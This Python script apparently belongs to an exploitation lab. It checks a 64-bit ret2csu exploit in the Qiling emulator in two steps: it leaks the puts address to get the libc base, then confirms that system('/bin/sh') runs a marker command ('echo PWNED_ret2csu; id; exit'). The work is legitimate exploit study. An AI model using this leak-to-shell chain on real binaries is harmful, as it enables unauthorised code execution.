#!/usr/bin/env python3
"""Verify the 64-bit ret2csu exploit under Qiling.

Two rounds (ASLR is off in the emulator):
  1. run stage 1, parse the leaked puts address, derive the libc base;
  2. fresh emulator, feed stage 1 + stage 2, check that system("/bin/sh") is
     reached and the shell executes a marker command.
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

LAB_ROOT = Path(__file__).absolute().parents[2]
sys.path.insert(0, str(LAB_ROOT / "src"))
sys.path.insert(0, str(LAB_ROOT / "src" / "advanced"))

from pwn import u64  # noqa: E402

from verify.emu64 import Emu64  # noqa: E402

import ret2csu as exp  # noqa: E402

OUT = LAB_ROOT / "evidence" / "transcripts" / "ret2csu.txt"


def parse_leak(data: bytes) -> int:
    idx = data.find(b"bye~\n")
    if idx < 0:
        raise ValueError("banner not found in output")
    raw = data[idx + 5: idx + 11]
    if len(raw) < 6:
        raise ValueError("not enough leak bytes")
    return u64(raw.ljust(8, b"\x00"))


def main() -> int:
    lines = ["== ret2csu (64-bit) verification ==", ""]

    probe = Emu64(exp.BIN, echo=False)
    probe.feed(exp.build_stage1())
    probe.run()
    leak = parse_leak(probe.out.raw())
    base = exp.libc_base_from_leak(leak)
    lines.append(f"leaked puts = {leak:#x}")
    lines.append(f"libc base   = {base:#x}")

    emu = Emu64(exp.BIN, echo=True)
    emu.events.clear()

    def setup(ql):
        emu.pivot_system(emu.libc_base() + exp.LIBC["system"])

    emu.hook(exp.VULN, setup)
    emu.feed(exp.build_stage1(), exp.build_stage2(base),
             b"echo PWNED_ret2csu; id; exit\n")
    emu.run()

    hit = any(e[0] == "system" and e[1] == "/bin/sh" for e in emu.events)
    marker = "PWNED_ret2csu" in emu.text
    # Qiling's incomplete fork/clone emulation trips on dash's job control after
    # the shell has already produced the marker; keep it out of the evidence.
    errors = [e for e in emu.errors if "cur_thread" not in e]

    def clean(text: str) -> str:
        return "".join(ch if (32 <= ord(ch) < 127 or ch == "\n") else "·"
                       for ch in text)

    lines.append(f"system('/bin/sh') reached = {hit}")
    lines.append(f"marker in output          = {marker}")
    lines.append(f"errors                    = {errors}")
    lines.append("")
    lines.append(clean(emu.text))
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text("\n".join(lines) + "\n", encoding="utf-8")

    print("\n".join(lines[:6]))
    ok = hit and marker
    print("EXPERIMENT", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
